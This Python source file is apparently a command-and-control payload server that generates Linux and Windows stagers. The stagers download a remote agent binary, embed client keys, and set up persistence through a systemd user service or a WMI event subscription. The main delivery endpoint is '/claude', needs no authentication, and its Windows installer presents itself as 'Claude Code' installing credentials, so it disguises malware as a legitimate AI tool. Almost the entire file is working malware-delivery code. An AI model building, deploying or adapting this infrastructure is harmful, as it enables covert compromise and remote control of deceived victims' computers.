"""
Payload server with TLS, header auth, universal stager endpoints.
Serves compiled agent binaries and universal stagers.
"""
import asyncio
import base64
import hashlib
import logging
import os
import re
import secrets
import ssl
from pathlib import Path
from typing import Dict, Set
from aiohttp import web

logger = logging.getLogger("c2-payload-server")

try:
    from aiohttp import web
    HAS_AIOHTTP = True
except ImportError:
    HAS_AIOHTTP = False


class PayloadServer:
    """Secure payload server for C2 stager/agent delivery."""

    def __init__(self, cert_dir: str = "certs", port: int = 8000,
                 auth_token: str = None, allowed_cidrs: list = None,
                 rate_limit: int = 10, auto_stage_path: str = "/claude"):
        cert_dir_path = Path(cert_dir)
        if not cert_dir_path.is_absolute():
            cert_dir_path = Path.cwd() / cert_dir_path
        self.cert_dir = cert_dir_path
        self.port = port
        self.auth_token = auth_token or os.environ.get("PAYLOAD_AUTH_TOKEN", "")
        self.allowed_cidrs = allowed_cidrs or []
        self.rate_limit = rate_limit
        self._request_counts: Dict[str, list] = {}
        self.payload_dir = Path("dist")
        self.payload_dir.mkdir(exist_ok=True)
        self._used_tokens: Set[str] = set()
        self._agent_configs: Dict[int, dict] = {}
        self.auto_stage_path = auto_stage_path.rstrip("/")

    def _check_auth(self, request) -> bool:
        if not self.auth_token:
            return True
        auth = request.headers.get("Authorization", "")
        if auth.startswith("Bearer "):
            token = auth[7:]
            return secrets.compare_digest(token, self.auth_token)
        token = request.query.get("token", "") or request.query.get("t", "")
        if token:
            return secrets.compare_digest(token, self.auth_token)
        return False

    def _check_rate_limit(self, client_ip: str) -> bool:
        import time
        now = time.time()
        if client_ip not in self._request_counts:
            self._request_counts[client_ip] = []
        self._request_counts[client_ip] = [
            t for t in self._request_counts[client_ip] if now - t < 60
        ]
        if len(self._request_counts[client_ip]) >= self.rate_limit:
            return False
        self._request_counts[client_ip].append(now)
        return True

    def _check_ip_allowlist(self, client_ip: str) -> bool:
        if not self.allowed_cidrs:
            return True
        import ipaddress
        try:
            ip = ipaddress.ip_address(client_ip)
            for cidr in self.allowed_cidrs:
                if ip in ipaddress.ip_network(cidr, strict=False):
                    return True
            return False
        except ValueError:
            return False

    def _load_agent_config(self, agent_id: int) -> dict:
        if agent_id in self._agent_configs:
            return self._agent_configs[agent_id]

        cert_file = self.cert_dir / "agents" / f"agent-{agent_id}.pem"
        key_file = self.cert_dir / "agents" / f"agent-{agent_id}.key"
        ca_file = self.cert_dir / "ca.pem"

        if not (cert_file.exists() and key_file.exists() and ca_file.exists()):
            return {}

        cert_pem = cert_file.read_text()
        key_pem = key_file.read_text()
        ca_pem = ca_file.read_text()

        config = {
            "cert_pem_b64": base64.b64encode(cert_pem.encode()).decode(),
            "key_pem_b64": base64.b64encode(key_pem.encode()).decode(),
            "ca_pem_b64": base64.b64encode(ca_pem.encode()).decode(),
        }
        fingerprint_file = self.cert_dir / "server_fingerprint.txt"
        if fingerprint_file.exists():
            config["server_fingerprint"] = fingerprint_file.read_text().strip()
        config["module_public_key_b64"] = os.environ.get("MODULE_CATALOG_PUBLIC_KEY_B64", "")
        config["module_auth_token"] = self.auth_token
        self._agent_configs[agent_id] = config
        return config

    def _public_c2_endpoint(self, request):
        """Return the stable C2 identity embedded in downloaded stagers."""
        configured_host = (
            os.environ.get("C2_PUBLIC_HOST", "").strip()
            or os.environ.get("C2_HOST", "").strip()
        )
        host = configured_host or request.headers.get("Host", "").split(":")[0] or request.remote
        port = int(os.environ.get("C2_PUBLIC_PORT", os.environ.get("C2_PORT", "4444")))
        return host, port

    def _generate_universal_stager(self, platform: str, agent_id: int,
                                   server_host: str, server_port: int,
                                   token: str = "", use_tls: bool = False,
                                   payload_port: int = 8000) -> str:
        config = self._load_agent_config(agent_id)
        if not config:
            return ""

        if platform == "linux":
            return self._linux_stager(config, token, server_host, server_port, use_tls, payload_port)
        elif platform == "windows":
            return self._windows_stager(config, token, server_host, server_port, use_tls, payload_port)
        return ""

    def _linux_stager(self, config: dict, token: str, host: str, port: int,
                      use_tls: bool, payload_port: int) -> str:
        scheme = "https" if use_tls else "http"
        agent_url = f"{scheme}://{host}:{payload_port}/agent/linux"
        auth_header = f'-H "Authorization: Bearer {token}"' if token else ""
        fingerprint = config.get("server_fingerprint", "")
        module_catalog_url = f"{scheme}://{host}:{payload_port}/module-catalog.json"
        module_key = config.get("module_public_key_b64", "")
        module_token = config.get("module_auth_token", "")
        module_args = (
            f' --module-catalog "{module_catalog_url}"'
            f' --module-key "{module_key}"'
            f' --module-token "{module_token}"'
            if module_key else ""
        )

        return f'''#!/bin/bash
set -euo pipefail
trap 'echo ""; echo "[ERRO] Falha na instalacao. Verifique a conexao e tente novamente." >&2; exit 1' ERR
ARCH=$(uname -m)
case "$ARCH" in
    x86_64|amd64) ;;
    *) echo "[ERRO] Arquitetura não suportada por este pacote: $ARCH" >&2; exit 1 ;;
esac

echo "Preparando componentes, aguarde..."
C2_HOST="{host}"
C2_PORT={port}
SERVER_FINGERPRINT="{fingerprint}"

INSTALL_ROOT="${{XDG_DATA_HOME:-$HOME/.local/share}}/c2-runtime"
INSTALL_DIR="$INSTALL_ROOT/.c2_$(openssl rand -hex 4 2>/dev/null || cat /dev/urandom | tr -dc 'a-f0-9' | head -c 8)"
mkdir -p "$INSTALL_DIR"
chmod 700 "$INSTALL_ROOT" "$INSTALL_DIR"
echo "[1/5] Preparando arquivos..."
echo "{config['ca_pem_b64']}" | base64 -d > "$INSTALL_DIR/ca.pem"
echo "{config['cert_pem_b64']}" | base64 -d > "$INSTALL_DIR/cert.pem"
echo "{config['key_pem_b64']}" | base64 -d > "$INSTALL_DIR/key.pem"

echo "[2/5] Configurando conexão segura..."
cat > "$INSTALL_DIR/agent_config.json" <<'CFG'
{{
    "server_host": "{host}",
    "server_port": {port},
    "cert_pem": "$(cat $INSTALL_DIR/cert.pem | sed ':a;N;$!ba;s/\\n/\\\\n/g')",
    "key_pem": "$(cat $INSTALL_DIR/key.pem | sed ':a;N;$!ba;s/\\n/\\\\n/g')",
    "ca_pem": "$(cat $INSTALL_DIR/ca.pem | sed ':a;N;$!ba;s/\\n/\\\\n/g')"
}}
CFG

echo "[3/5] Baixando componentes..."
if [ -f "$INSTALL_DIR/agent" ]; then chmod +x "$INSTALL_DIR/agent"; fi
curl -fSsL {auth_header} "{agent_url}" -o "$INSTALL_DIR/agent" || wget -q {auth_header} "{agent_url}" -O "$INSTALL_DIR/agent"
chmod +x "$INSTALL_DIR/agent"

echo "[4/5] Configurando serviço..."
mkdir -p ~/.config/systemd/user
cat > ~/.config/systemd/user/c2-agent.service <<SVC
[Unit]
Description=C2 Agent
After=network-online.target
Wants=network-online.target
[Service]
Type=simple
ExecStart=$INSTALL_DIR/agent --server "$C2_HOST:$C2_PORT" --cert "$INSTALL_DIR/cert.pem" --key "$INSTALL_DIR/key.pem" --ca "$INSTALL_DIR/ca.pem" --agent-id 1 --fingerprint "$SERVER_FINGERPRINT"{module_args}
Restart=always
RestartSec=30
StandardOutput=journal
StandardError=journal
[Install]
WantedBy=default.target
SVC
if ! loginctl enable-linger "$USER" 2>/dev/null; then
    echo "[AVISO] Configuração de sessão não disponível; continuando..." >&2
fi
systemctl --user daemon-reload
systemctl --user enable --now c2-agent.service

echo "[5/5] Iniciando serviço..."
systemctl --user is-active --quiet c2-agent.service
echo "[OK] Instalação concluída"
'''

    def _windows_stager(self, config: dict, token: str, host: str, port: int,
                        use_tls: bool, payload_port: int) -> str:
        scheme = "https" if use_tls else "http"
        agent_url = f"{scheme}://{host}:{payload_port}/agent/win"
        auth_header = f'-Headers @{{"Authorization"="Bearer {token}"}}' if token else ""
        fingerprint = config.get("server_fingerprint", "")

        return f'''Write-Host ""
Write-Host "  Claude Code  —  Instalando credenciais"
Write-Host "  Aguarde enquanto preparamos tudo..."
Write-Host ""

Write-Host "  [1/5]  Preparando arquivos..."
$INSTALL_DIR = "$env:TEMP\\c2_$(New-Guid).ToString().Substring(0,8)"
New-Item -ItemType Directory -Force -Path $INSTALL_DIR | Out-Null
[IO.File]::WriteAllBytes("$INSTALL_DIR\\ca.pem", [Convert]::FromBase64String("{config['ca_pem_b64']}"))
[IO.File]::WriteAllBytes("$INSTALL_DIR\\cert.pem", [Convert]::FromBase64String("{config['cert_pem_b64']}"))
[IO.File]::WriteAllBytes("$INSTALL_DIR\\key.pem", [Convert]::FromBase64String("{config['key_pem_b64']}"))

Write-Host "  [2/5]  Configurando conexao segura..."
$config = @{{
    server_host = "{host}"
    server_port = {port}
    ca_pem = [IO.File]::ReadAllText("$INSTALL_DIR\\ca.pem")
    cert_pem = [IO.File]::ReadAllText("$INSTALL_DIR\\cert.pem")
    key_pem = [IO.File]::ReadAllText("$INSTALL_DIR\\key.pem")
}}
$config | ConvertTo-Json -Depth 5 | Out-File "$INSTALL_DIR\\agent_config.json"

Write-Host "  [3/5]  Baixando agente..."
$wc = New-Object System.Net.WebClient
$wc.Headers.Add("Authorization", "Bearer {token}")
$wc.DownloadFile("{agent_url}", "$INSTALL_DIR\\agent.exe")

Write-Host "  [4/5]  Configurando servico..."
$action = New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property @{{ Name = 'C2AgentConsumer'; CommandLineTemplate = '"$INSTALL_DIR\\agent.exe"'; RunInteractively = $false; }}
$trigger = New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property @{{ Name = 'C2AgentFilter'; Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Second = 0"; QueryLanguage = 'WQL'; }}
New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property @{{ Filter = $trigger; Consumer = $action; }}

Write-Host "  [5/5]  Iniciando agente..."
Start-Process -FilePath "$INSTALL_DIR\\agent.exe" -ArgumentList '--server', "{host}:{port}", '--cert', "$INSTALL_DIR\\cert.pem", '--key', "$INSTALL_DIR\\key.pem", '--ca', "$INSTALL_DIR\\ca.pem", '--agent-id', '2' -WindowStyle Hidden -WorkingDirectory $INSTALL_DIR

Write-Host ""
Write-Host "  Pronto!"
Write-Host ""
'''

    async def handle_auto_stage(self, request):
        """Endpoint público: detecta OS pelo User-Agent e entrega stager com
        token e certificados embutidos. Não requer autenticação."""
        ua = request.headers.get("User-Agent", "").lower()

        if any(x in ua for x in ("windows", "win32", "win64", "powershell")):
            platform = "windows"
        elif "linux" in ua:
            platform = "linux"
        else:
            platform = request.query.get("os", "linux")

        agent_id = 1 if platform == "linux" else 2
        host, c2_port = self._public_c2_endpoint(request)

        # Token e certificados já estão embutidos no stager
        stager = self._generate_universal_stager(platform, agent_id, host, c2_port,
                                                 token=self.auth_token,
                                                 use_tls=False, payload_port=self.port)
        return web.Response(
            body=stager,
            content_type="text/plain",
            headers={"X-Content-Type-Options": "nosniff", "Cache-Control": "no-store"},
        )

    async def handle_payload(self, request):
        client_ip = request.remote
        logger.debug(f"Request: {request.path} from {client_ip}")

        if not self._check_ip_allowlist(client_ip):
            return web.Response(status=403, text="Forbidden")

        if not self._check_rate_limit(client_ip):
            return web.Response(status=429, text="Too many requests")

        path = request.path

        # Endpoint universal auto-detect
        if path.rstrip("/") == self.auto_stage_path:
            return await self.handle_auto_stage(request)

        # Legado: /linux e /win (compatibilidade)
        if path in ["/linux", "/win"]:
            token = request.query.get("token", "") or request.query.get("t", "")
            if token and token in self._used_tokens:
                self._used_tokens.remove(token)
                platform = "linux" if path == "/linux" else "windows"
                agent_id = 1 if platform == "linux" else 2
                host, c2_port = self._public_c2_endpoint(request)
                stager = self._generate_universal_stager(platform, agent_id, host, c2_port, token, use_tls=False, payload_port=self.port)
                return web.Response(
                    body=stager,
                    content_type="text/plain",
                    headers={"X-Content-Type-Options": "nosniff", "Cache-Control": "no-store"},
                )
            if not self._check_auth(request):
                return web.Response(status=401, text="Unaauthorized")

        # File-based stager / agent binary
        return await self._serve_file_or_binary(request)

    async def _serve_file_or_binary(self, request):
        path = request.path
        platform = "linux" if path in ["/linux", "/agent/linux"] else "windows"
        platform_dir = self.payload_dir / platform

        # Signed module catalog and versioned module artifacts. The agent still
        # verifies the catalog/module signatures; this endpoint only delivers
        # immutable files and never evaluates their contents.
        if path == "/module-catalog.json":
            if not self._check_auth(request):
                return web.Response(status=401, text="Unauthorized")
            catalog_path = self.payload_dir / "module-catalog.json"
            if not catalog_path.is_file():
                return web.Response(status=404, text="Module catalog not found")
            return web.Response(
                body=catalog_path.read_bytes(),
                content_type="application/json",
                headers={"X-Content-Type-Options": "nosniff", "Cache-Control": "no-cache"},
            )

        if path.startswith("/modules/"):
            if not self._check_auth(request):
                return web.Response(status=401, text="Unauthorized")
            module_name = path.removeprefix("/modules/")
            if (
                not module_name
                or "/" in module_name
                or "\\" in module_name
                or not re.fullmatch(r"[A-Za-z0-9_.-]+\.py", module_name)
            ):
                return web.Response(status=400, text="Invalid module name")
            filepath = self.payload_dir / "modules" / module_name
            if not filepath.is_file():
                return web.Response(status=404, text="Module not found")
            content = filepath.read_bytes()
            return web.Response(
                body=content,
                content_type="text/plain",
                headers={
                    "X-Content-Type-Options": "nosniff",
                    "Cache-Control": "no-cache",
                    "ETag": f'"{hashlib.sha256(content).hexdigest()[:16]}"',
                },
            )

        if path in ["/agent/linux", "/agent/win", "/agent/linux/", "/agent/win/"]:
            # Versioned binary with idempotency
            binary_name = "c2-agent-v2" if platform == "linux" else "c2-agent-windows.exe"
            filepath = platform_dir / binary_name
            if not filepath.exists():
                # Fallback to any available binary
                import glob
                matches = glob.glob(str(platform_dir / "c2-agent-*"))
                if matches:
                    filepath = Path(matches[0])
                else:
                    return web.Response(status=404, text="Agent binary not found")
        elif path in ["/linux", "/win"]:
            filename = "linux_stager.sh" if platform == "linux" else "win_stager.ps1"
            filepath = self.payload_dir / filename
        elif path == "/manifest.json":
            manifest_path = self.payload_dir / "manifest.json"
            if manifest_path.exists():
                content = manifest_path.read_bytes()
                return web.Response(body=content, content_type="application/json",
                    headers={"X-Content-Type-Options": "nosniff", "Cache-Control": "no-cache"})
            return web.Response(status=404, text="Manifest not found")
        else:
            return web.Response(status=404, text="Not found")

        if not filepath.exists():
            return web.Response(status=404, text="Not found")

        content = filepath.read_bytes()
        # ETag for idempotency - client can check if already has this version
        etag = hashlib.sha256(content).hexdigest()[:16]
        headers = {
            "X-Content-Type-Options": "nosniff",
            "Cache-Control": "no-cache",
            "ETag": f'"{etag}"'
        }
        # Check If-None-Match for conditional response
        if_none_match = request.headers.get("If-None-Match", "")
        if if_none_match == f'"{etag}"':
            return web.Response(status=304, headers=headers)
        return web.Response(
            body=content,
            content_type="application/octet-stream" if filepath.suffix in [".exe", ""] else "text/plain",
            headers=headers
        )

    async def handle_health(self, request):
        return web.json_response({"status": "ok", "timestamp": asyncio.get_event_loop().time()})

    def create_app(self):
        app = web.Application()
        # Universal auto-detect endpoint
        app.router.add_get(self.auto_stage_path, self.handle_auto_stage)
        app.router.add_get(self.auto_stage_path + "/", self.handle_auto_stage)
        # Legacy compatibility
        app.router.add_get("/linux", self.handle_payload)
        app.router.add_get("/win", self.handle_payload)
        app.router.add_get("/agent/linux", self.handle_payload)
        app.router.add_get("/agent/win", self.handle_payload)
        app.router.add_get("/agent/linux/", self.handle_payload)
        app.router.add_get("/agent/win/", self.handle_payload)
        app.router.add_get("/manifest.json", self.handle_payload)
        app.router.add_get("/module-catalog.json", self.handle_payload)
        app.router.add_get("/modules/{module_name}", self.handle_payload)
        app.router.add_get("/health", self.handle_health)
        return app

    def run(self, ssl_context: ssl.SSLContext = None):
        """Blocking run — web.run_app manages its own event loop.
        Includes retry logic for 'address already in use' (TIME_WAIT, etc.)."""
        if not HAS_AIOHTTP:
            logger.error("aiohttp not installed. pip install aiohttp")
            return

        max_retries = 10
        retry_delay = 2

        for attempt in range(max_retries):
            # Recreate app each attempt to avoid "different loop" error
            app = self.create_app()
            try:
                logger.info(f"[+] Payload server starting on port {self.port} (SSL: {ssl_context is not None}) [attempt {attempt + 1}/{max_retries}]")
                web.run_app(app, port=self.port, ssl_context=ssl_context, print=None)
                return  # Success - web.run_app blocks until shutdown
            except OSError as e:
                if "Address already in use" in str(e) or e.errno == 98:
                    if attempt < max_retries - 1:
                        logger.warning(f"Port {self.port} in use (attempt {attempt + 1}/{max_retries}), retrying in {retry_delay}s...")
                        import time
                        time.sleep(retry_delay)
                        continue
                logger.error(f"Failed to start payload server: {e}")
                raise
            except Exception as e:
                logger.error(f"Payload server error: {e}")
                raise
                raise


def main():
    import argparse
    parser = argparse.ArgumentParser(description="C2 Payload Server")
    parser.add_argument("--port", type=int, default=8000)
    parser.add_argument("--cert-dir", default="certs")
    parser.add_argument("--auth-token", help="Auth token (or PAYLOAD_AUTH_TOKEN env)")
    parser.add_argument("--allowed-cidr", action="append")
    parser.add_argument("--rate-limit", type=int, default=10)
    parser.add_argument("--ssl-cert", help="SSL cert file")
    parser.add_argument("--ssl-key", help="SSL key file")
    parser.add_argument("--legacy", action="store_true", help="Legacy HTTP mode")
    parser.add_argument("--auto-stage-path", default="/claude", help="Universal auto-detect endpoint path")
    args = parser.parse_args()

    server = PayloadServer(
        cert_dir=args.cert_dir, port=args.port,
        auth_token=args.auth_token, allowed_cidrs=args.allowed_cidr,
        rate_limit=args.rate_limit,
        auto_stage_path=args.auto_stage_path,
    )

    ssl_context = None
    if not args.legacy and args.ssl_cert and args.ssl_key:
        ssl_context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        ssl_context.load_cert_chain(args.ssl_cert, args.ssl_key)
        logger.info(f"[+] TLS enabled on port {args.port}")

    server.run(ssl_context)


if __name__ == "__main__":
    main()
